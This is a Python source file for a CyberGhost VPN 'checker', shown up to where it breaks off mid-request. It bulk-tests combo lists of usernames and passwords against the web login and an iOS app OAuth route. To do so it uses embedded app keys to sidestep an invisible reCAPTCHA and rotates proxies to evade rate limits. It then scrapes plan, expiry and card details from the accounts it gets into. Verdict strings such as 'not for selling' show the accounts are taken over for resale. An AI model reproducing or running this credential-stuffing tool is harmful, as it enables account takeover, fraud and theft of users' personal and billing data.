"""CyberGhost VPN checker (requests-only, no browser).

Route: GET my.cyberghostvpn.com/login (csrfToken cookie +
_csrfToken form field) -> POST /api/login {username,
password, _csrfToken, keep, locale, redirectTo}.
⚠️ 2026-12-15 (Mohamad: his account is valid, we said
wrong): the login form carries an INVISIBLE reCAPTCHA
(data-size=invisible, grecaptcha.execute() before submit,
g-recaptcha-response in the serialized form). Without a
captcha token the server answers 400 {"error":"Invalid
credentials"} — IDENTICAL for a known-valid account and a
nonexistent dummy, on every owned egress, email or bare
username, plain or Chrome-TLS headers. So that reply is a
captcha gate, NOT proof of wrong password, and is
classified "captcha" (retrying), never wrong_password.
App API hunted same day: v2-api.cyberghostvpn.com
/v2/my/account = 401 empty, POST /v2/my/account/jwt = 401
empty for Basic/JSON/form dummy with app headers (needs a
web session / app token we don't have); api2 = 404.
200 {"redirect": ...} = login ok (still unproven live).
Account pages are server-rendered: /overview, /account,
/subscriptions (unauthenticated -> /login?redirectTo=...).

⚠️ PREMIUM DETECTION IS HARD (Mohamad's warning): a
successful login alone proves NOTHING about premium.
CyberGhost has no free tier in the app sense, but expired /
cancelled / trial-ended accounts still log in fine, and the
account pages upsell everywhere. So premium is claimed ONLY
on explicit subscription evidence:
  1. a future expiry/valid-until/renewal date found in
     subscription context, or
  2. "N days left/remaining" (N>0) in subscription context, or
  3. explicit active status together with a plan/duration.
Expired only on past expiry date or explicit expired text.
Free only on explicit "no active subscription" text.
Anything else = plan_unknown, is_premium=None — never
invented Free, never stocked. 2FA/problem never stocked.
Credentials via owned egress pool only, never free pool.
Passwords never printed.
"""
from __future__ import annotations

import html as _html
import json
import os
import re
import threading
import time
import uuid
from datetime import date, timedelta

import streamcheck as sc

SERVICE = "CyberGhost"
EMOJI = "👻"
CMD = "cyberghost"
TV_CMD = "cyberghost"
BULK_CAP = 500
BULK_CONCURRENCY = 2
BULK_DELAY_S = 0.5
GATE_START = 1
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://my.cyberghostvpn.com"
CG_APP_BASE = "https://api.cyberghostvpn.com/cg"
_APP_KEY = "62a5e450747a7419de1366a96f17e1f7954fa"
_APP_SIG = "46a64e8a92827823ccfada011688072b0163eeb%26"

decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_cyberghost_accounts_detailed(data, cap=BULK_CAP):
    """mail:pass AND username:pass (CyberGhost logins are
    often a bare username, not an email)."""
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    out, seen = [], set()
    skipped = duplicates = capped = lines = 0
    for line in text.splitlines():
        if not line.strip():
            continue
        lines += 1
        acc = sc.parse_line(line)
        if not acc and "|" in line:
            # hits-file shape: user:pass | Plan: ... | Expiry: ...
            acc = sc.parse_line(line.split("|")[0].strip())
            if not acc:
                m = re.match(
                    r"^\s*([A-Za-z0-9._%+-]{3,64})\s*[:]"
                    r"\s*(\S+)\s*$",
                    line.split("|")[0].strip())
                if m:
                    acc = {"email": m.group(1),
                           "password": m.group(2).strip(
                               '"\'')}
        if not acc:
            m = re.match(r"^\s*([A-Za-z0-9._%+-]{3,64})\s*[:|]\s*(\S+)\s*$",
                         line.strip())
            if m and "@" not in m.group(1):
                acc = {"email": m.group(1),
                       "password": m.group(2).strip().strip('"\'')}
        if not acc:
            skipped += 1
            continue
        key = acc["email"].lower()
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        if len(out) >= cap:
            capped += 1
            continue
        out.append(acc)
    return {"accounts": out, "skipped": skipped,
            "duplicates": duplicates, "capped": capped,
            "lines": lines, "cap": cap}


def parse_cyberghost_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())


def extract_cyberghost_code(text):
    return None


def _proxies():
    env = os.environ.get("CYBERGHOST_PROXIES", "").strip()
    if env:
        return [p.strip() for p in env.split(",") if p.strip()]
    pool = ["socks5h://127.0.0.1:%d" % p
            for p in (18081, 18082, 18083, 18084, 18085)]
    pool.append(os.environ.get("RESI_PROXY"))
    return list(dict.fromkeys(p for p in pool if p))


_ROT = {"bad_until": {}, "last_use": {}}
_ROT_LOCK = threading.Lock()
PER_IP_MIN_INTERVAL_S = 2.0
ROTATE_VERDICTS = ("rate_limited", "captcha", "bot_blocked",
                   "network_error", "network_timeout",
                   "geo_blocked")


def _next_proxy():
    pool = _proxies()
    if not pool:
        return None
    while True:
        now = time.time()
        with _ROT_LOCK:
            healthy = [p for p in pool
                       if _ROT["bad_until"].get(p, 0) <= now]
            if healthy:
                cand = min(healthy, key=lambda p:
                           _ROT["last_use"].get(p, 0))
                wait = (_ROT["last_use"].get(cand, 0)
                        + PER_IP_MIN_INTERVAL_S - now)
                if wait <= 0:
                    _ROT["last_use"][cand] = now
                    return cand
            else:
                cand = min(pool, key=lambda p:
                           _ROT["bad_until"].get(p, 0))
                wait = _ROT["bad_until"].get(cand, 0) - now
                if wait <= 0:
                    _ROT["last_use"][cand] = now
                    return cand
                if wait > 30:
                    return None
        time.sleep(min(max(wait, 0.05), 5.0))


def _mark_bad(proxy, verdict=None):
    if proxy:
        ttl = 30 if verdict in ("network_error",
                                "network_timeout") else 180
        with _ROT_LOCK:
            _ROT["bad_until"][proxy] = time.time() + ttl


def _session(proxy=None):
    return sc.make_session(
        BASE, BASE + "/login",
        proxy=proxy if proxy is not None
        else os.environ.get("RESI_PROXY"))


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email)
                        if email and "@" in email else email,
                        "checked_at": sc.checked_at()},
            "token": None}


# ---------- account-page parsing (subscription truth) ----------

def _page_text(raw):
    text = re.sub(r"(?is)<(script|style)[^>]*>.*?</\1>", " ",
                  raw or "")
    text = re.sub(r"(?s)<[^>]+>", "\n", text)
    text = _html.unescape(text)
    lines = [re.sub(r"\s+", " ", ln).strip()
             for ln in text.splitlines()]
    return "\n".join(ln for ln in lines if ln)


_MONTHS = {m: i + 1 for i, m in enumerate(
    ("january february march april may june july august "
     "september october november december").split())}
_MONTHS.update({m[:3]: i for m, i in list(_MONTHS.items())})


def _parse_date(s):
    if not s:
        return None
    s = str(s).strip()
    m = re.search(r"(20\d{2})-(\d{1,2})-(\d{1,2})", s)
    if m:
        try:
            return date(int(m.group(1)), int(m.group(2)),
                        int(m.group(3)))
        except ValueError:
            return None
    m = re.search(r"(\d{1,2})[./](\d{1,2})[./](20\d{2})", s)
    if m:
        try:
            return date(int(m.group(3)), int(m.group(2)),
                        int(m.group(1)))
        except ValueError:
            return None
    m = re.search(r"([A-Za-z]+)\s+(\d{1,2}),?\s+(20\d{2})", s)
    if m and m.group(1).lower() in _MONTHS:
        try:
            return date(int(m.group(3)),
                        _MONTHS[m.group(1).lower()],
                        int(m.group(2)))
        except ValueError:
            return None
    m = re.search(r"(\d{1,2})\s+([A-Za-z]+)\s+(20\d{2})", s)
    if m and m.group(2).lower() in _MONTHS:
        try:
            return date(int(m.group(3)),
                        _MONTHS[m.group(2).lower()],
                        int(m.group(1)))
        except ValueError:
            return None
    return None


_EXPIRY_CTX = re.compile(
    r"(expir\w*|valid until|valid through|renews? on|"
    r"renewal date|next (?:billing|payment|charge)|"
    r"subscription (?:ends?|end date)|ends? on|until)",
    re.I)
_DATE_RE = re.compile(
    r"(20\d{2}-\d{1,2}-\d{1,2}|\d{1,2}[./]\d{1,2}[./]20\d{2}|"
    r"[A-Za-z]+ \d{1,2},? 20\d{2}|\d{1,2} [A-Za-z]+ 20\d{2})")


def _context_dates(text):
    """Dates that appear in subscription/expiry context."""
    out = []
    for line in text.splitlines():
        if _EXPIRY_CTX.search(line):
            for dm in _DATE_RE.finditer(line):
                d = _parse_date(dm.group(1))
                if d:
                    out.append(d)
    # embedded JSON keys, e.g. "expiryDate":"2027-01-01"
    for m in re.finditer(
            r'"(?:expir\w*|validUntil|renewal\w*|endDate|'
            r'nextBilling\w*)"\s*:\s*"([^"]+)"', text, re.I):
        d = _parse_date(m.group(1))
        if d:
            out.append(d)
    return out


# ---------- full-capture mining (embedded JSON + labels) ----------
_SECRET_KEY = re.compile(
    r"(token|csrf|password|passwd|secret|session|cookie|"
    r"credential|private|api[_-]?key|auth|bearer|cvv|cvc|"
    r"card[_-]?(?:number|num)|iban|otp|pin_code|"
    r"dedicated[_-]?ip[_-]?token|redeem)", re.I)
_LONG_BLOB = re.compile(r"^[A-Za-z0-9+/=_-]{40,}$")


def _safe_value(v):
    if isinstance(v, bool) or isinstance(v, (int, float)):
        return v
    if isinstance(v, str):
        s = v.strip()
        if not s or len(s) > 120 or _LONG_BLOB.match(s):
            return None
        if "@" in s and re.search(r"[\w.+-]+@[\w-]+\.", s):
            return sc.mask_email(s) if "@" in s else s
        if re.fullmatch(r"(?:\d[ -]?){13,19}", s):
            return "****" + re.sub(r"\D", "", s)[-4:]
        return s
    return None


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 5 or len(out) > 200:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            key = str(k)
            if _SECRET_KEY.search(key):
                continue
            path = "%s.%s" % (prefix, key) if prefix else key
            if isinstance(v, (dict, list)):
                if isinstance(v, list) and v and all(
                        not isinstance(x, (dict, list))
                        for x in v):
                    vals = [_safe_value(x) for x in v[:8]]
                    vals = [x for x in vals if x is not None]
                    if vals:
                        out[path] = ", ".join(str(x)
                                              for x in vals)
                elif v:
                    if isinstance(v, list):
                        out[path + " (count)"] = len(v)
                    _flatten(v, path, out, depth + 1)
            else:
                sv = _safe_value(v)
                if sv is not None:
                    out[path] = sv
    elif isinstance(obj, list):
        for x in obj[:5]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _embedded_json(raw):
    objs = []
    for m in re.finditer(
            r'<script[^>]*(?:type="application/json"|'
            r'id="__NEXT_DATA__")[^>]*>(.*?)</script>',
            raw or "", re.S | re.I):
        try:
            objs.append(json.loads(_html.unescape(m.group(1))))
        except Exception:
            continue
    for m in re.finditer(
            r"(?:window\.__\w+|__INITIAL_STATE__|__DATA__)"
            r"\s*=\s*(\{.*?\});?\s*</script>", raw or "",
            re.S):
        try:
            objs.append(json.loads(m.group(1)))
        except Exception:
            continue
    # data-* attributes carrying JSON
    for m in re.finditer(r'data-[\w-]+="(\{[^"]+\})"',
                         raw or ""):
        try:
            objs.append(json.loads(_html.unescape(m.group(1))))
        except Exception:
            continue
    return objs


def _extra_fields(raw, text):
    extra = {}
    for obj in _embedded_json(raw):
        for path, value in _flatten(obj).items():
            leaf = path.rsplit(".", 1)[-1].lower()
            if leaf in ("id", "uuid") and \
                    isinstance(value, str) and len(value) > 24:
                continue
            if path not in extra:
                extra[path] = value
    # label: value lines from rendered pages
    for line in (text or "").splitlines():
        m = re.match(r"^([A-Za-z][A-Za-z /&()'-]{2,40})"
                     r"\s*:\s*(.{1,80})$", line)
        if m and not _SECRET_KEY.search(m.group(1)):
            sv = _safe_value(m.group(2))
            if sv is not None:
                extra.setdefault(m.group(1).strip(), sv)
    return dict(list(extra.items())[:80])


def _deep_leaf(extra, names):
    wanted = {n.lower() for n in names}
    for path, value in (extra or {}).items():
        if path.rsplit(".", 1)[-1].lower() in wanted:
            return value
    return None


def _label_value(text, labels):
    lines = [ln.strip() for ln in (text or "").splitlines()
             if ln.strip()]
    wanted = [lb.lower() for lb in labels]
    for i, line in enumerate(lines):
        low = line.lower().rstrip(":")
        for lb in wanted:
            if low == lb and i + 1 < len(lines):
                return lines[i + 1][:80]
            m = re.match(re.escape(lb) + r"\s*:\s*(.+)$",
                         line, re.I)
            if m:
                return m.group(1).strip()[:80]
    return None


def _date_field(text, extra, labels, json_names):
    raw_v = _label_value(text, labels) or \
        _deep_leaf(extra, json_names)
    d = _parse_date(str(raw_v)) if raw_v else None
    return d.isoformat() if d else None


def build_capture(email, pages, live_check=None):
    """pages: list of raw HTML strings from account pages."""
    raw = "\n".join(pages or [])
    text = _page_text(raw)
    low = text.lower()
    today = date.today()

    dates = _context_dates(text + "\n" + raw)
    expiry = max(dates) if dates else None
    days = (expiry - today).days if expiry else None

    days_left = None
    m = re.search(r"(\d{1,5})\s*days?\s*(?:left|remaining)",
                  low)
    if m:
        days_left = int(m.group(1))
    if days is None and days_left is not None:
        days = days_left

    plan = None
    m = re.search(
        r"(cyberghost(?:\s*vpn)?\s*(?:premium|basic|"
        r"security suite|dedicated ip)?\s*[-–]?\s*"
        r"(?:\d+\s*(?:years?|months?|days?))?)", low)
    if m and ("premium" in m.group(1) or
              re.search(r"\d+\s*(?:years?|months?)",
                        m.group(1))):
        plan = m.group(1).strip().title()
    if not plan:
        m = re.search(r"(\d+)\s*[- ]?(years?|months?)\s*"
                      r"(?:plan|subscription)", low)
        if m:
            plan = "%s %s plan" % (m.group(1), m.group(2))

    explicit_expired = bool(re.search(
        r"subscription (?:has )?expired|expired on|"
        r"your plan (?:has )?ended", low))
    explicit_none = bool(re.search(
        r"no active subscription|don'?t have (?:an? )?"
        r"(?:active )?subscription|no subscription found|"
        r"you are (?:currently )?on (?:the )?free", low))
    active_word = bool(re.search(
        r"subscription[^.\n]{0,40}\bactive\b|"
        r"\bactive\b[^.\n]{0,40}subscription|"
        r"plan[^.\n]{0,30}\bactive\b", low))
    cancelled = True if re.search(
        r"auto[- ]?renew\w*[^.\n]{0,30}(?:off|disabled|"
        r"cancelled|canceled)|subscription cancelled|"
        r"you cancelled", low) else None
    auto_renew = None
    if re.search(r"auto[- ]?renew\w*[^.\n]{0,30}"
                 r"(?:on|enabled|active)", low):
        auto_renew = True
    elif cancelled:
        auto_renew = False
    on_hold = True if re.search(
        r"on hold|payment failed|grace period|past due|"
        r"billing (?:issue|problem)", low) else None
    trial = True if re.search(r"\btrial\b", low) and \
        re.search(r"trial[^.\n]{0,40}(?:active|days|ends)",
                  low) else None

    # --- strict premium decision (see module docstring) ---
    proof = None
    if expiry and days is not None and days >= 0:
        is_premium, proof = True, "future expiry date"
    elif days_left is not None and days_left > 0:
        is_premium, proof = True, "days left > 0"
    elif active_word and plan:
        is_premium, proof = True, "active status + plan"
    elif explicit_expired or (expiry and days is not None
                              and days < 0):
        is_premium, proof = False, "expired"
    elif explicit_none:
        is_premium, proof = False, "no active subscription"
    else:
        is_premium, proof = None, None

    expired = True if (explicit_expired or
                       (expiry and days is not None
                        and days < 0)) else None
    twofa = True if re.search(
        r"two[- ]factor[^.\n]{0,40}(?:enabled|on|active)|"
        r"2fa[^.\n]{0,30}(?:enabled|on)", low) else None
    problem = True if re.search(
        r"account (?:suspended|banned|disabled|locked)|"
        r"\bsuspended\b|\bbanned\b", low) else None

    devices_count = None
    m = re.search(r"(\d+)\s*(?:of|/)\s*(\d+)\s*devices", low)
    if m:
        devices_count = "%s/%s" % (m.group(1), m.group(2))
    else:
        m = re.search(r"(?:up to\s*)?(\d+)\s*(?:simultaneous\s*)?"
                      r"devices", low)
        if m:
            devices_count = int(m.group(1))
    card_brand = card_last4 = None
    m = re.search(r"(visa|mastercard|amex|american express|"
                  r"discover|paypal)[^0-9]{0,20}(?:\*{2,}|x{2,}|"
                  r"ending in\s*)?(\d{4})?", low)
    if m:
        card_brand = m.group(1).title()
        card_last4 = m.group(2)
    price = currency = None
    m = re.search(r"([€$£])\s*(\d+[.,]\d{2})", text)
    if m:
        currency, price = m.group(1), m.group(2)
    country = None
    m = re.search(r"country[:\s]+([A-Za-z ]{2,30})", text)
    if m:
        country = sc.country_label(m.group(1).strip())
    username = None
    m = re.search(r"username[:\s]+([A-Za-z0-9._%+-]{3,64})",
                  text, re.I)
    if m:
        username = m.group(1)
    member_since = None
    m = re.search(r"(?:member since|registered|created)"
                  r"[^0-9A-Za-z]{0,10}(" + _DATE_RE.pattern +
                  r")", text, re.I)
    if m:
        d = _parse_date(m.group(1))
        member_since = d.isoformat() if d else None
    dedicated_ip = True if "dedicated ip" in low and \
        re.search(r"dedicated ip[^.\n]{0,40}(?:active|"
                  r"included|enabled)", low) else None

    # ---- full capture mining ----
    extra = _extra_fields(raw, text)

    def lv(*labels):
        return _label_value(text, labels)

    def dl(*names):
        return _deep_leaf(extra, names)

    def has(*words):
        return True if any(w in low for w in words) and \
            re.search(r"(?:active|enabled|included|on\b|"
                      r"purchased|subscribed)", low) else None

    account_id = dl("accountId", "account_id", "userId",
                    "user_id", "customerId")
    if isinstance(account_id, str) and len(account_id) > 24:
        account_id = None
    full_name = lv("name", "full name") or dl(
        "fullName", "displayName", "name")
    if full_name and len(str(full_name)) > 60:
        full_name = None
    email_verified = True if re.search(
        r"email[^.\n]{0,30}(?:verified|confirmed)", low) \
        else dl("emailVerified", "email_verified",
                "isEmailVerified")
    if not isinstance(email_verified, bool):
        email_verified = None
    language = lv("language", "locale") or dl(
        "language", "locale", "lang")
    timezone = lv("timezone", "time zone") or dl(
        "timezone", "timeZone")
    subscription_id = dl("subscriptionId", "subscription_id",
                         "orderId", "order_id")
    if isinstance(subscription_id, str) and \
            len(subscription_id) > 24:
        subscription_id = None
    plan_duration = lv("duration", "plan duration",
                       "subscription length") or dl(
        "duration", "planDuration", "subscriptionLength")
    billing_cycle = lv("billing cycle", "billing period",
                       "renewal period") or dl(
        "billingCycle", "billingPeriod", "renewalPeriod",
        "interval")
    purchase_date = _date_field(
        text, extra,
        ("purchase date", "start date", "subscribed on",
         "subscription start", "order date"),
        ("purchaseDate", "startDate", "subscribedAt",
         "createdAt", "orderDate"))
    next_billing = _date_field(
        text, extra,
        ("next billing date", "next payment", "renewal date",
         "renews on", "next charge"),
        ("nextBillingDate", "nextPaymentDate", "renewalDate",
         "nextChargeDate"))
    if next_billing and not expiry:
        expiry = _parse_date(next_billing)
        days = (expiry - today).days if expiry else days
        if expiry and days is not None and days >= 0 and \
                is_premium is None:
            is_premium, proof = True, "next billing date"
    renewal_price = lv("renewal price", "renews at",
                       "next payment amount") or dl(
        "renewalPrice", "nextPaymentAmount", "renewalAmount")
    discount = lv("discount", "savings", "you save") or dl(
        "discount", "discountPercent", "savings")
    cancel_date = _date_field(
        text, extra, ("cancelled on", "cancellation date",
                      "cancel date"),
        ("cancelledAt", "cancellationDate", "cancelDate"))
    invoices_count = len(re.findall(r"\binvoice\b", low)) \
        or dl("invoices (count)", "invoiceCount")
    transactions = dl("transactions (count)",
                      "transactionCount", "payments (count)")
    card_expiry = None
    m = re.search(r"(?:expires?|expiry|valid thru)[^0-9]{0,15}"
                  r"(0[1-9]|1[0-2])\s*/\s*(\d{2,4})", low)
    if m:
        card_expiry = "%s/%s" % (m.group(1), m.group(2))
    payment_type = lv("payment method", "payment type",
                      "paid via", "billed via") or dl(
        "paymentMethod", "paymentType", "gateway",
        "paymentGateway", "processor")
    if payment_type and len(str(payment_type)) > 40:
        payment_type = None
    billing_country = lv("billing country") or dl(
        "billingCountry", "countryCode", "country_code")
    if billing_country:
        billing_country = sc.country_label(
            str(billing_country).strip()) or billing_country
    devices_used = devices_limit = None
    if isinstance(devices_count, str) and "/" in devices_count:
        devices_used, devices_limit = devices_count.split("/", 1)
    devices_list = dl("devices", "deviceNames",
                      "registeredDevices")
    platforms = sorted({p for p in (
        "Windows", "macOS", "Android", "iOS", "Linux",
        "Chrome", "Firefox", "Smart TV", "Router")
        if p.lower() in low and re.search(
            r"(?:device|registered|active|added)", low)})
    last_device = _date_field(
        text, extra, ("date added", "added on",
                      "last device added"),
        ("addedAt", "deviceAddedAt", "registeredAt"))
    dip_location = lv("dedicated ip location",
                      "dedicated ip country",
                      "chosen location") or dl(
        "dedicatedIpLocation", "dedicatedIpCountry")
    dip_status = ("active" if dedicated_ip else
                  "token to redeem" if re.search(
                      r"redeem (?:your )?token", low) else
                  lv("dedicated ip status") or dl(
                      "dedicatedIpStatus"))
    addons = [name for name, keys in (
        ("Security Suite", ("security suite",)),
        ("Antivirus", ("antivirus",)),
        ("Privacy Guard", ("privacy guard",)),
        ("Security Updater", ("security updater",)),
        ("Identity Guard", ("identity guard",)),
        ("Leak Monitor", ("leak monitor",)),
        ("Smart DNS", ("smart dns", "smartdns")),
        ("Dedicated IP", ("dedicated ip",)),
        ("Browser Extensions", ("browser extension",)),
    ) if any(k in low for k in keys) and has(
        *[k for k in keys])]
    twofa_method = lv("two-factor method", "2fa method",
                      "authentication method") or dl(
        "twoFactorMethod", "mfaMethod", "authMethod")
    password_changed = _date_field(
        text, extra, ("password last changed",
                      "last password change"),
        ("passwordChangedAt", "passwordUpdatedAt"))
    referral_left = lv("invites left", "referrals left",
                       "friends you can invite") or dl(
        "invitesLeft", "referralsLeft", "remainingInvites")
    referral_days = lv("free days earned",
                       "referral free days") or dl(
        "referralFreeDays", "freeDaysEarned")
    credits = lv("credits", "balance", "account credit") \
        or dl("credits", "balance", "accountCredit")

    cap = {
        "membership": ("Premium" if is_premium else
                       "Free/Expired" if is_premium is False
                       else "Plan unknown"),
        "plan": plan,
        "subscription_status": (
            "active" if is_premium else
            "expired" if expired else
            "no subscription" if explicit_none else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else (
            False if is_premium is False else None),
        "plan_unknown": True if is_premium is None else None,
        "premium_proof": proof,
        "expiry": expiry.isoformat() if expiry else None,
        "days_left": days,
        "auto_renew": auto_renew,
        "on_hold": on_hold,
        "cancelled": cancelled,
        "expired": expired,
        "twofa": twofa,
        "problem": problem,
        "trial": trial,
        "price": price,
        "currency": currency,
        "payment_method": card_brand,
        "card_brand": card_brand,
        "card_last4": card_last4,
        "devices_count": devices_count,
        "dedicated_ip": dedicated_ip,
        "username": username or (email if email and
                                 "@" not in email else None),
        "email_masked": sc.mask_email(email)
        if email and "@" in email else None,
        "country": country,
        "member_since": member_since,
        "account_id": account_id,
        "full_name": full_name,
        "email_verified": email_verified,
        "language": language,
        "timezone": timezone,
        "subscription_id": subscription_id,
        "plan_duration": plan_duration,
        "billing_cycle": billing_cycle,
        "purchase_date": purchase_date,
        "next_billing_date": next_billing,
        "renewal_price": renewal_price,
        "discount": discount,
        "cancel_date": cancel_date,
        "invoices_count": invoices_count or None,
        "transactions_count": transactions,
        "payment_type": payment_type,
        "card_expiry": card_expiry,
        "billing_country": billing_country,
        "devices_used": devices_used,
        "devices_limit": devices_limit,
        "devices_list": devices_list,
        "device_platforms": ", ".join(platforms)
        if platforms else None,
        "last_device_added": last_device,
        "dedicated_ip_status": dip_status,
        "dedicated_ip_location": dip_location,
        "addons": ", ".join(addons) if addons else None,
        "security_suite": True if "Security Suite" in addons
        else None,
        "antivirus": True if "Antivirus" in addons else None,
        "identity_guard": True if "Identity Guard" in addons
        else None,
        "smart_dns": True if "Smart DNS" in addons else None,
        "twofa_method": twofa_method,
        "password_changed": password_changed,
        "referral_invites_left": referral_left,
        "referral_free_days": referral_days,
        "credits": credits,
        "extra_fields": extra or None,
        "login_route": "my.cyberghostvpn.com/api/login "
                       "user:pass",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}


_ACCOUNT_PATHS = ("/overview", "/subscriptions", "/account",
                  "/devices", "/vpn", "/dedicated-ip",
                  "/security-suite", "/smart-dns",
                  "/identity-guard", "/payment-details",
                  "/invoices", "/refer-a-friend")
_NAV_HINTS = ("device", "vpn", "dedicated", "security",
              "smart-dns", "smartdns", "identity",
              "subscription", "payment", "invoice",
              "billing", "refer", "account", "overview",
              "settings", "addon", "download")


def _nav_paths(pages, seen):
    """Same-host account links found in fetched pages."""
    out = []
    for raw in pages or []:
        for m in re.finditer(r'href="([^"#]+)"', raw or ""):
            href = _html.unescape(m.group(1))
            if href.startswith(BASE):
                href = href[len(BASE):]
            if not href.startswith("/") or \
                    href.startswith("//"):
                continue
            path = href.split("?")[0].rstrip("/") or "/"
            low = path.lower()
            if path in seen or path in out:
                continue
            if any(w in low for w in ("logout", "login",
                                      "delete", "cancel",
                                      "checkout", "order",
                                      "buy", "upgrade")):
                continue
            if any(h in low for h in _NAV_HINTS):
                out.append(path)
    return out[:8]
_PROBLEM_WORDS = ("suspended", "banned", "disabled",
                  "locked", "deactivated")


def _app_headers(auth):
    return {"User-Agent": "okhttp/4.10.0.1",
            "Accept": "application/json",
            "Accept-Language": "en-GB,en;q=0.9",
            "Content-Type": "application/json",
            "Authorization": auth}


def _check_app_once(email, password, session=None):
    """iOS app route (merged 2026-12-15 from Mohamad's
    cyberghost_checker script, analysed text-only): OAuth
    PLAINTEXT x_auth client_auth -> /users/me JSON. No
    invisible reCAPTCHA on this route."""
    s = session or _session()
    gid = str(uuid.uuid4()).upper()
    auth = ('OAuth oauth_version="1.0",'
            'oath_signature_method="PLAINTEXT",'
            'oauth_consumer_key="%s",oauth_signature="%s"'
            % (_APP_KEY, _APP_SIG))
    params = ("installation_id=%s&os=iOS&partnersId=1"
              "&osver=17.6.1&version=415&language=en"
              "&region=US&flags=0" % gid)
    body = json.dumps({
        "x_auth_username": email, "x_auth_mode": "client_auth",
        "x_auth_machinename": "iPhone13,3", "reset": "0",
        "x_auth_password": password, "x_auth_machineid": gid,
        "applicationLaunches": 21})
    try:
        resp = s.post(CG_APP_BASE + "/oauth/access_token?"
                      + params, data=body,
                      headers=_app_headers(auth), timeout=20)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "CyberGhost app login network error (%s)."
                     % type(exc).__name__, email)
    text = resp.text or ""
    if "MAXIMUM ACTIVATIONS REACHED" in text:
        cap = build_capture(email, [],
                            live_check="app login: maximum "
                                       "activations reached")
        cap["problem"] = True
        return {"alive": True, "verdict": "problem",
                "detail": "CyberGhost maximum activations "
                          "reached — not for selling.",
                "email": email, "capture": cap, "token": None}
    if "NOT FOUND OR WRONG PASSWORD" in text or \
            resp.status_code == 404:
        return _fail("wrong_password",
                     "CyberGhost app: not found or wrong "
                     "password.", email)
    if "Access denied" in text or resp.status_code == 429:
        return _fail("rate_limited",
                     "CyberGhost app access denied / "
                     "rate-limited.", email)
    try:
        data = json.loads(text)
    except Exception:
        data = None
    if not isinstance(data, dict) or \
            not data.get("oauth_token"):
        cls = sc.classify_error(SERVICE, resp.status_code, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "CyberGhost app login HTTP %s, no token."
                     % resp.status_code, email)
    token_auth = ('OAuth oauth_version="1.0",'
                  'oath_signature_method="PLAINTEXT",'
                  'oauth_consumer_key="%s",oauth_token="%s",'
                  'oauth_signature="%s%s"'
                  % (_APP_KEY, data["oauth_token"], _APP_SIG,
                     data.get("oauth_token_secret", "")))
    me_params = ("installation_id=%s&os=iOS&partnersId=1"
                 "&osver=17.6.1&version=415&language=en"
                 "&region=US&applicationLaunches=21&flags=17"
                 % gid)
    try:
        me = s.get(CG_APP_BASE + "/users/me?" + me_params,
                   headers=_app_headers(token_auth),
                   timeout=20)
    except Exception as exc:
        return _fail("network_error",
                     "CyberGhost /users/me network error (%s)."
                     % type(exc).__name__, email)
    me_text = me.text or ""
    if "Access denied" in me_text:
        return _fail("rate_limited",
                     "CyberGhost /users/me access denied.",
                     email)
    cap = build_capture(email, [me_text],
                        live_check="app login ok; /users/me ok")
    cap["login_route"] = "api.cyberghostvpn.com/cg app OAuth"

    def grab(pat):
        m = re.search(pat, me_text)
        return m.group(1) if m else None

    plan = grab(r'"default_string"\s*:\s*"([^"]+)"')
    expiry = grab(r'"gracePeriodUntil"\s*:\s*"([^ "]+)')
    days = grab(r'"days_left"\s*:\s*(\d+)')
    max_dev = grab(r'"max_devices"\s*:\s*(\d+)')
    recurring = grab(r'"recurring"\s*:\s*(\d+)')
    paid_trial = grab(r'"hasPaidTrial"\s*:\s*(\w+)')
    has_sub = "subscriptions_id" in me_text
    if plan:
        cap["plan"] = plan
    if expiry:
        cap["expiry"] = expiry[:10]
    if days is not None:
        cap["days_left"] = int(days)
    if max_dev:
        cap["devices_limit"] = int(max_dev)
        cap.setdefault("devices_count", int(max_dev))
    if recurring is not None:
        cap["auto_renew"] = recurring == "1"
    if paid_trial is not None:
        cap["trial"] = paid_trial.lower() == "true"
    inactive = bool(plan and "inactive" in plan.lower())
    if has_sub and not inactive and (
            (days is not None and int(days) > 0) or
            cap.get("is_premium") is True or plan):
        cap["is_premium"] = True
        cap["membership"] = "Premium"
        cap["subscription_status"] = "active"
        cap["plan_active"] = True
        cap.pop("plan_unknown", None)
        cap["premium_proof"] = "app /users/me subscription"
    elif not has_sub or inactive:
        cap["is_premium"] = False
        cap["membership"] = "Free/Expired"
        cap["subscription_status"] = "no subscription"
        cap["plan_active"] = False
        cap.pop("plan_unknown", None)
    cap = {k: v for k, v in cap.items()
           if v not in (None, "", [], {})}
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "CyberGhost 2FA enabled — not for "
                          "selling.", "email": email,
                "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "CyberGhost account problem.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "CyberGhost app login ok.",
            "email": email, "capture": cap, "token": None}


def _check_web_once(email, password, session=None):
    s = session or _session()
    try:
        r = sc.request(s, "get", BASE + "/login", timeout=25)
        m = re.search(r'name="_csrfToken"[^>]*value="([^"]+)"',
                      r.text or "")
        if not m:
            cls = sc.classify_error(SERVICE, r.status_code,
                                    r.text or "")
            if cls:
                return _fail(cls[0], cls[1], email)
            return _fail("bot_blocked",
                         "CyberGhost login page gave no CSRF "
                         "token (bot wall?).", email)
        resp = sc.request(
            s, "post", BASE + "/api/login",
            data={"_csrfToken": m.group(1), "username": email,
                  "password": password, "keep": "1",
                  "locale": "en", "redirectTo": ""},
            headers={"Referer": BASE + "/login",
